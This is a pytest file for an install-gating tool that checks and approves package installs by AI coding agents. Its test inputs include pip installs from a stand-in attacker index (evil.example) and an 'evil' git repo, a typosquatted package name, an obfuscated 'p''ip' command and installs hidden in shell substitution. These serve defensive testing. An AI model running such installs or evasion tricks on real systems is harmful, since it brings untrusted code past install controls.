"""Tests for real enforcement decisions (passport + policy + allowance + approvals)."""

from __future__ import annotations

import pytest

from installgate.enforce import EnforcementEngine, extract_install_segments
from installgate.models import PackageRef
from installgate.runtime import Runtime


def _runtime(tmp_path) -> Runtime:
    return Runtime(tmp_path / "data", allow_live=False)


def _passport(rt: Runtime, **spec):
    base = {"subject": "claude-code", "ttl_minutes": 60}
    return rt.passports.issue({**base, **spec}, use=True)


def test_passthrough_for_non_install_commands(tmp_path):
    rt = _runtime(tmp_path)
    for command in ("ls -la", "pip --version", "npm test", "git status"):
        result = rt.engine.decide_command(command, require_passport=False)
        assert result["decision"] == "PASS_THROUGH"
        assert result["allowed"] is True
        assert result["install_detected"] is False
        assert result["exit_code"] == 0


def test_missing_passport_fails_closed(tmp_path):
    rt = _runtime(tmp_path)
    result = rt.engine.decide_command("pip install requests", require_passport=True)
    assert result["install_detected"] is True
    assert result["decision"] == "DENY"
    assert result["allowed"] is False
    assert result["exit_code"] == 3
    assert any("passport" in reason.lower() for reason in result["reasons"])


def test_signed_passport_allows_exact_package_with_artifact_hash(tmp_path):
    rt = _runtime(tmp_path)
    _passport(rt, ecosystems=["pypi"], packages=["pypi:requests"])
    result = rt.engine.decide_command("pip install requests", agent="claude-code")
    assert result["decision"] == "ALLOW"
    assert result["allowed"] is True
    assert result["exit_code"] == 0
    pkg = result["packages"][0]
    assert pkg["package"] == "pypi:requests@2.32.5"
    assert pkg["policy_verdict"] == "ALLOW"
    assert pkg["policy_score"] == 0
    assert len(pkg["artifact"]["sha256"]) == 64
    assert pkg["artifact"]["available"] is True
    assert pkg["artifact"]["findings_count"] == 0
    assert pkg["passport"]["allowed"] is True
    assert pkg["approval"]["available"] is False
    assert result["event"]["actionId"].startswith("enf_")
    assert result["event"]["decision"] == "allow"
    assert result["receipts"][0]["artifact"]["sha256"] == pkg["artifact"]["sha256"]
    assert rt.store.get(pkg["receipt_id"]) is not None
    assert rt.ledger.verify(rt.store)["valid"] is True


def test_passport_scope_violation_denies_even_if_policy_would_allow(tmp_path):
    rt = _runtime(tmp_path)
    _passport(rt, ecosystems=["pypi"], packages=["pypi:requests"])
    result = rt.engine.decide_command("pip install flask")
    assert result["decision"] == "DENY"
    assert result["allowed"] is False
    pkg = result["packages"][0]
    assert pkg["policy_verdict"] == "ALLOW"
    assert pkg["passport"]["allowed"] is False
    assert any("not covered" in reason for reason in pkg["reasons"])
    assert result["exit_code"] == 3


def test_eligible_block_requires_one_time_approval_then_allows_once(tmp_path):
    rt = _runtime(tmp_path)
    _passport(rt, ecosystems=["pypi"], packages=["pypi:*"])
    first = rt.engine.decide_command("pip install reqeusts", agent="claude-code")
    assert first["decision"] == "APPROVAL_REQUIRED"
    assert first["allowed"] is False
    assert first["exit_code"] == 2
    pkg = first["packages"][0]
    assert pkg["policy_verdict"] == "BLOCK"
    assert pkg["policy_score"] == 80
    assert pkg["passport"]["allowed"] is True
    assert pkg["approval"]["available"] is False
    assert "approval" in pkg["approval"]["reason"].lower()
    assert pkg["artifact"]["sha256"]

    receipt = first["receipts"][0]
    sha = receipt["artifact"]["sha256"]
    ticket = rt.approvals.issue(receipt, reason="owner confirmed this exact package for a test", ttl_minutes=10)
    assert ticket["payload"]["artifactSha256"] == sha

    # Dry run: sees the approval but must NOT consume it.
    dry = rt.engine.decide_command("pip install reqeusts", consume_approval=False)
    assert dry["decision"] == "ALLOW_ONCE"
    assert dry["allowed"] is True
    assert dry["packages"][0]["approval"]["consumed"] is False
    assert rt.approvals.get(ticket["id"])["status"] == "issued"

    # First real enforcement consumes the ticket.
    allowed = rt.engine.decide_command("pip install reqeusts", agent="claude-code")
    assert allowed["decision"] == "ALLOW_ONCE"
    assert allowed["allowed"] is True
    assert allowed["exit_code"] == 0
    assert allowed["packages"][0]["approval"]["consumed"] is True
    assert rt.approvals.get(ticket["id"])["status"] == "consumed"

    # Replay is denied: approval is one-time.
    replay = rt.engine.decide_command("pip install reqeusts", agent="claude-code")
    assert replay["decision"] == "APPROVAL_REQUIRED"
    assert replay["allowed"] is False


def test_approval_is_bound_to_artifact_hash_not_just_name(tmp_path):
    rt = _runtime(tmp_path)
    _passport(rt, ecosystems=["pypi"], packages=["pypi:*"])
    blocked = rt.engine.decide_command("pip install reqeusts")
    receipt = blocked["receipts"][0]
    rt.approvals.issue(receipt, reason="owner confirmed exact artifact")
    # Simulate a different artifact hash on a subsequent enforcement attempt.
    original_artifact = receipt.get("artifact")
    assert original_artifact["sha256"]
    # Tamper the ticket to another sha256: signature fails AND hash does not match.
    ticket = rt.approvals.list()[0]
    stored = rt.approvals.get(ticket["id"])
    tampered_ticket = {
        **stored["ticket"],
        "payload": {**stored["ticket"]["payload"], "artifactSha256": "0" * 64},
    }
    assert rt.approvals.verify(tampered_ticket)["valid"] is False
    result = rt.approvals.match(
        ecosystem="pypi",
        name="reqeusts",
        version="0.0.1",
        artifact_sha256="0" * 64,
    )
    assert result["ok"] is False


def test_inalienable_policy_block_can_never_be_approved(tmp_path):
    rt = _runtime(tmp_path)
    _passport(rt, ecosystems=["npm"], packages=["npm:*"], allow_install_scripts=True)
    result = rt.engine.decide_command("npm install analytics-sdk-pro", agent="claude-code")
    assert result["decision"] == "DENY"
    assert result["allowed"] is False
    assert result["exit_code"] == 3
    pkg = result["packages"][0]
    assert pkg["approval"]["available"] is False
    assert "ARTIFACT_EXFILTRATION" in pkg["approval"]["inalienable_codes"]
    assert any("inalienable" in reason.lower() for reason in pkg["reasons"])


def test_unwrapped_and_obfuscated_pip_commands_are_parsed(tmp_path):
    rt = _runtime(tmp_path)
    _passport(rt, ecosystems=["pypi"], packages=["pypi:requests"])
    for command in (
        "python -m pip install requests",
        "python3 -m pip install requests",
        "pip install --no-deps requests",
        "sudo env FOO=bar pip install requests",
        "pip install 'requests'",
        "p''ip install requests",
        "echo installing && pip install requests",
    ):
        result = rt.engine.decide_command(command)
        assert result["install_detected"] is True, command
        assert result["packages"][0]["package"] == "pypi:requests@2.32.5", command
        assert result["decision"] == "ALLOW", command


def test_unknown_registry_or_editable_install_fails_closed(tmp_path):
    rt = _runtime(tmp_path)
    _passport(rt, ecosystems=["pypi", "npm"], packages=["*"])
    for command in (
        "pip install --index-url https://evil.example/simple requests",
        "pip install -e .",
        "pip install git+https://github.com/evil/pkg.git",
        "pip install --extra-index-url https://evil.example requests",
    ):
        result = rt.engine.decide_command(command)
        assert result["decision"] == "DENY", command
        assert result["allowed"] is False, command
        assert result["exit_code"] == 3, command


def test_mixed_command_requires_approval_for_whole_transaction(tmp_path):
    rt = _runtime(tmp_path)
    _passport(rt, ecosystems=["pypi"], packages=["pypi:*"])
    result = rt.engine.decide_command("pip install requests reqeusts")
    assert result["install_detected"] is True
    assert len(result["packages"]) == 2
    assert {p["name"] for p in result["packages"]} == {"requests", "reqeusts"}
    assert result["decision"] == "APPROVAL_REQUIRED"
    assert result["allowed"] is False
    assert result["exit_code"] == 2


def test_npm_install_and_npx_are_gated(tmp_path):
    rt = _runtime(tmp_path)
    _passport(rt, ecosystems=["npm"], packages=["npm:lodash"])
    allowed = rt.engine.decide_command("npm install lodash")
    assert allowed["decision"] == "ALLOW"
    assert allowed["packages"][0]["package"] == "npm:lodash@4.17.21"
    scope_denied = rt.engine.decide_command("npm install express")
    assert scope_denied["decision"] == "DENY"
    assert scope_denied["packages"][0]["passport"]["allowed"] is False


def test_vet_package_helper_builds_command(tmp_path):
    rt = _runtime(tmp_path)
    _passport(rt, ecosystems=["pypi"], packages=["pypi:requests"])
    result = rt.engine.vet_package("pypi", "requests", "2.32.5")
    assert result["decision"] == "ALLOW"
    assert EnforcementEngine.command_for("pypi", "requests", "2.32.5") == "pip install requests==2.32.5"
    assert EnforcementEngine.command_for("npm", "lodash", "4.17.21") == "npm install lodash@4.17.21"
    with pytest.raises(ValueError):
        EnforcementEngine.command_for("gem", "x")


def test_extract_install_segments_handles_shell_substitution():
    segments = extract_install_segments("echo $(pip install reqeusts) && npm install lodash")
    packages = [(p.ecosystem, p.name) for seg in segments for p in seg.packages]
    assert ("pypi", "reqeusts") in packages
    assert ("npm", "lodash") in packages
    assert extract_install_segments("ls -la") == []


def test_format_result_is_human_readable(tmp_path):
    rt = _runtime(tmp_path)
    _passport(rt, ecosystems=["pypi"], packages=["pypi:*"])
    result = rt.engine.decide_command("pip install reqeusts")
    text = EnforcementEngine.format_result(result)
    assert "APPROVAL_REQUIRED" in text or "BLOCK" in text or "approval" in text.lower()
    assert "reqeusts" in text
